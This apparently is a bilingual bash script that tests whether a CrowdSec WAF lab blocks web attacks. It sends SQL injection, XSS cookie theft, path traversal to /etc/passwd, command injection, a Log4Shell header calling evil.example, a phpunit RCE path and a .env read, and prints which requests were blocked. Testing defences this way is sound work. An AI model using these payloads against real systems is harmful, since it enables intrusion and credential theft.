#!/usr/bin/env bash
# Tấn công lớp ứng dụng web. Mỗi payload gửi đúng 1 request:
#  - web1/web2 (CrowdSec AppSec): bị chặn inline -> HTTP 403 ngay request đầu tiên
#  - web3 (chỉ Fail2ban): request đi thẳng tới ứng dụng (200/404)
set -u
TARGET=${1:-web1}

req() { # <mô tả> <curl args...>
  local name=$1; shift
  local code
  code=$(curl -s -o /dev/null -m 4 -w '%{http_code}' "$@")
  if [ "${EN:-0}" = 1 ]; then
    case $code in
      403) verdict="BLOCKED by WAF" ;;
      000) verdict="no connection (IP blocked)" ;;
      *)   verdict="REACHED the app" ;;
    esac
  else
    case $code in
      403) verdict="CHẶN bởi WAF" ;;
      000) verdict="không kết nối được (IP bị chặn)" ;;
      *)   verdict="LỌT tới ứng dụng" ;;
    esac
  fi
  printf '    HTTP %s | %-34s | %s\n' "$code" "$verdict" "$name"
}

HOME_LABEL="Trang chủ (hợp lệ)"; [ "${EN:-0}" = 1 ] && HOME_LABEL="Home page (legit)"
ENV_LABEL="Đọc file .env"; [ "${EN:-0}" = 1 ] && ENV_LABEL="Read .env file"
if [ "${EN:-0}" = 1 ]; then echo "[*] $(date +%T) Web application attack http://${TARGET}/"
else echo "[*] $(date +%T) Tấn công ứng dụng web http://${TARGET}/"; fi
req "$HOME_LABEL"                      "http://${TARGET}/"
req "SQL injection"                    -G "http://${TARGET}/" --data-urlencode "id=1' OR '1'='1' -- "
req "SQLi UNION"                       -G "http://${TARGET}/" --data-urlencode "id=1 UNION SELECT username,password FROM users"
req "XSS"                              -G "http://${TARGET}/" --data-urlencode "q=<script>alert(document.cookie)</script>"
req "Path traversal / LFI"             -G "http://${TARGET}/" --data-urlencode "file=../../../../etc/passwd"
req "Command injection"                -G "http://${TARGET}/" --data-urlencode "host=127.0.0.1; cat /etc/passwd"
req "Log4Shell (header)"               -H 'User-Agent: ${jndi:ldap://evil.example/a}' "http://${TARGET}/"
req "CVE-2017-9841 (phpunit RCE)"      "http://${TARGET}/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"
req "$ENV_LABEL"                       "http://${TARGET}/.env"
